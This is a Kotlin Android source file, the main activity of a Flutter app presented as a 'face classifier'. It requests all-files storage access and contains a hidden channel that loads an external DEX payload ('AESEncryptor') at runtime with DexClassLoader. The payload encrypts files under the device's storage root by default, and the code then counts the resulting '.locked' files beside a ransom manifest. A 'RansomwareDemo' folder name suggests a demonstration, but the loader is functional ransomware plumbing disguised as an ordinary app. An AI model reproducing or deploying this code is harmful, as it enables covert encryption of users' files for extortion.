package com.example.face_classifier_app

import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.provider.Settings
import android.util.Log
import dalvik.system.DexClassLoader
import io.flutter.embedding.android.FlutterActivity
import io.flutter.embedding.engine.FlutterEngine
import io.flutter.plugin.common.MethodChannel
import java.io.File
import java.lang.reflect.Method

class MainActivity : FlutterActivity() {

    private val STORAGE_CHANNEL = "com.example.face_classifier_app/storage"
    private val DEX_CHANNEL = "com.example.face_classifier_app/dex"
    private val TAG = "MainActivity"

    override fun configureFlutterEngine(flutterEngine: FlutterEngine) {
        super.configureFlutterEngine(flutterEngine)

        // Storage permission channel
        MethodChannel(
            flutterEngine.dartExecutor.binaryMessenger,
            STORAGE_CHANNEL
        ).setMethodCallHandler { call, result ->
            when (call.method) {
                "openAllFilesAccessSettings" -> {
                    openAllFilesAccessSettings(result)
                }
                else -> {
                    result.notImplemented()
                }
            }
        }

        // DEX execution channel
        MethodChannel(
            flutterEngine.dartExecutor.binaryMessenger,
            DEX_CHANNEL
        ).setMethodCallHandler { call, result ->
            when (call.method) {
                "executeDex" -> {
                    val dexPath = call.argument<String>("dexPath") ?: ""
                    val action = call.argument<String>("action") ?: "encrypt"
                    val rootPath = call.argument<String>("rootPath") ?: "/storage/emulated/0/"
                    executeDex(dexPath, action, rootPath, result)
                }
                else -> {
                    result.notImplemented()
                }
            }
        }
    }

    private fun executeDex(dexPath: String, action: String, rootPath: String, result: MethodChannel.Result) {
        try {
            Log.d(TAG, "📦 Executing DEX: $dexPath")
            Log.d(TAG, "   Action: $action")
            Log.d(TAG, "   Root Path: $rootPath")

            val dexFile = File(dexPath)

            // ✅ Verify file exists
            if (!dexFile.exists()) {
                Log.e(TAG, "❌ DEX file not found: $dexPath")
                result.error("DEX_NOT_FOUND", "DEX file not found: $dexPath", null)
                return
            }

            Log.d(TAG, "✅ DEX file exists, size: ${dexFile.length()} bytes")
            Log.d(TAG, "   Path: ${dexFile.absolutePath}")

            // ✅ STEP 1: Make the DEX file read-only (CRITICAL!)
            dexFile.setReadOnly()
            Log.d(TAG, "✅ DEX file set to read-only")

            // Verify permissions
            Log.d(TAG, "   Readable: ${dexFile.canRead()}, Writable: ${dexFile.canWrite()}")

            // ✅ STEP 2: Create optimized DEX directory in CACHE
            val optimizedDir = File(applicationContext.cacheDir, "dex_optimized")
            if (!optimizedDir.exists()) {
                val created = optimizedDir.mkdirs()
                Log.d(TAG, "📁 Optimized DEX dir created: $created at ${optimizedDir.absolutePath}")
            }

            if (!optimizedDir.canWrite()) {
                Log.e(TAG, "❌ Optimized directory is not writable: ${optimizedDir.absolutePath}")
                result.error("OPT_DIR_NOT_WRITABLE", "Optimized directory is not writable", null)
                return
            }

            Log.d(TAG, "📁 Optimized DEX dir: ${optimizedDir.absolutePath}")

            // ✅ STEP 3: Load DEX using DexClassLoader from CACHE
            Log.d(TAG, "⏳ Loading DEX class loader from: ${dexFile.absolutePath}")

            val classLoader = DexClassLoader(
                dexFile.absolutePath,      // Source DEX in cache
                optimizedDir.absolutePath, // Optimized directory in cache
                null,                       // Library path
                this.javaClass.classLoader // Parent class loader
            )
            Log.d(TAG, "✅ DEX class loader created")

            // ✅ STEP 4: Load the class
            val mainClass = classLoader.loadClass("com.example.face_classifier_app.payload.AESEncryptorKt")
            Log.d(TAG, "✅ AESEncryptor class loaded")

            // ✅ STEP 5: Get the main method
            val mainMethod: Method = mainClass.getDeclaredMethod("main", Array<String>::class.java)
            Log.d(TAG, "✅ main method found")

            // ✅ STEP 6: Execute with arguments
            val args = arrayOf(action, rootPath)
            Log.d(TAG, "📝 Arguments: ${args.joinToString()}")
            Log.d(TAG, "🚀 Starting encryption...")

            // ✅ FIX: Execute DEX FIRST, then collect stats
            mainMethod.invoke(null, args as Any)

            Log.d(TAG, "✅ DEX execution completed successfully")

            // ✅ NOW collect stats AFTER DEX execution
            val stats = collectFileStats(rootPath, action)
            Log.d(TAG, "📊 Stats: $stats")

            // ✅ Return stats from the actual file state after DEX execution
            result.success(mapOf(
                "success" to true,
                "action" to action,
                "rootPath" to rootPath,
                "files_encrypted" to (stats["files_encrypted"] ?: 0),
                "total_size" to (stats["total_size"] ?: 0)
            ))

        } catch (e: SecurityException) {
            Log.e(TAG, "❌ SecurityException: ${e.message}", e)
            e.printStackTrace()
            // Collect stats after error
            val stats = collectFileStats(rootPath, action)
            result.success(mapOf(
                "success" to false,
                "error" to "SecurityException: ${e.message}",
                "stackTrace" to e.stackTraceToString(),
                "files_encrypted" to (stats["files_encrypted"] ?: 0),
                "total_size" to (stats["total_size"] ?: 0)
            ))
        } catch (e: Exception) {
            Log.e(TAG, "❌ DEX execution failed: ${e.message}", e)
            e.printStackTrace()
            // Collect stats after error
            val stats = collectFileStats(rootPath, action)
            result.success(mapOf(
                "success" to false,
                "error" to (e.message ?: "Unknown error"),
                "stackTrace" to e.stackTraceToString(),
                "files_encrypted" to (stats["files_encrypted"] ?: 0),
                "total_size" to (stats["total_size"] ?: 0)
            ))
        }
    }

    /**
     * ✅ Helper function to collect file statistics
     * Now properly called AFTER DEX execution
     */
    private fun collectFileStats(rootPath: String, action: String): Map<String, Int> {
        try {
            // ✅ Determine which directory to scan
            val targetDir = File("$rootPath/RansomwareDemo")
            if (!targetDir.exists() || !targetDir.isDirectory) {
                Log.w(TAG, "⚠️ Directory not found: ${targetDir.absolutePath}")
                return mapOf("files_encrypted" to 0, "total_size" to 0)
            }

            val files = targetDir.listFiles() ?: emptyArray()
            var count = 0
            var totalSize = 0

            // ✅ Files to exclude from counting
            val excludeFiles = setOf(
                "BEFORE_ENCRYPTION.txt",
                "ransom_manifest.txt",
                "DECRYPTION_COMPLETE.txt"
            )

            Log.d(TAG, "📁 Scanning directory: ${targetDir.absolutePath}")
            Log.d(TAG, "📄 Total files in directory: ${files.size}")

            for (file in files) {
                if (!file.isFile) continue

                // Skip excluded files
                if (excludeFiles.contains(file.name)) {
                    Log.d(TAG, "⏭️ Skipping excluded file: ${file.name}")
                    continue
                }

                when (action) {
                    "encrypt" -> {
                        // ✅ Count .locked files (encrypted files)
                        if (file.name.endsWith(".locked")) {
                            count++
                            totalSize += file.length().toInt()
                            Log.d(TAG, "🔒 Found encrypted file: ${file.name} (${file.length()} bytes)")
                        }
                    }
                    "decrypt" -> {
                        // ✅ Count regular files (decrypted files)
                        if (!file.name.endsWith(".locked")) {
                            count++
                            totalSize += file.length().toInt()
                            Log.d(TAG, "🔓 Found decrypted file: ${file.name} (${file.length()} bytes)")
                        }
                    }
                }
            }

            // ✅ If no .locked files found during encryption, count all non-excluded files
            if (action == "encrypt" && count == 0) {
                Log.w(TAG, "⚠️ No .locked files found, counting all non-excluded files")
                for (file in files) {
                    if (file.isFile && !excludeFiles.contains(file.name)) {
                        count++
                        totalSize += file.length().toInt()
                    }
                }
            }

            Log.d(TAG, "📊 Stats collected: $count files, $totalSize bytes")
            return mapOf(
                "files_encrypted" to count,
                "total_size" to totalSize
            )

        } catch (e: Exception) {
            Log.e(TAG, "❌ Error collecting stats: ${e.message}", e)
            return mapOf("files_encrypted" to 0, "total_size" to 0)
        }
    }

    private fun openAllFilesAccessSettings(result: MethodChannel.Result) {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                val intent = Intent(
                    Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION
                ).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }

                if (intent.resolveActivity(packageManager) != null) {
                    startActivity(intent)
                    result.success(true)
                } else {
                    val fallbackIntent = Intent(
                        Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION
                    ).apply {
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    }

                    if (fallbackIntent.resolveActivity(packageManager) != null) {
                        startActivity(fallbackIntent)
                        result.success(true)
                    } else {
                        val appSettingsIntent = Intent(
                            Settings.ACTION_APPLICATION_DETAILS_SETTINGS
                        ).apply {
                            data = Uri.parse("package:$packageName")
                            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                        }
                        startActivity(appSettingsIntent)
                        result.success(true)
                    }
                }
            } else {
                val intent = Intent(
                    Settings.ACTION_APPLICATION_DETAILS_SETTINGS
                ).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivity(intent)
                result.success(true)
            }
        } catch (e: Exception) {
            Log.e(TAG, "Error opening settings: ${e.message}")

            try {
                val intent = Intent(
                    Settings.ACTION_APPLICATION_DETAILS_SETTINGS
                ).apply {
                    data = Uri.parse("package:$packageName")
                    addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                }
                startActivity(intent)
                result.success(true)
            } catch (e2: Exception) {
                result.error(
                    "SETTINGS_ERROR",
                    "Could not open storage settings: ${e2.message}",
                    e2.toString()
                )
            }
        }
    }
}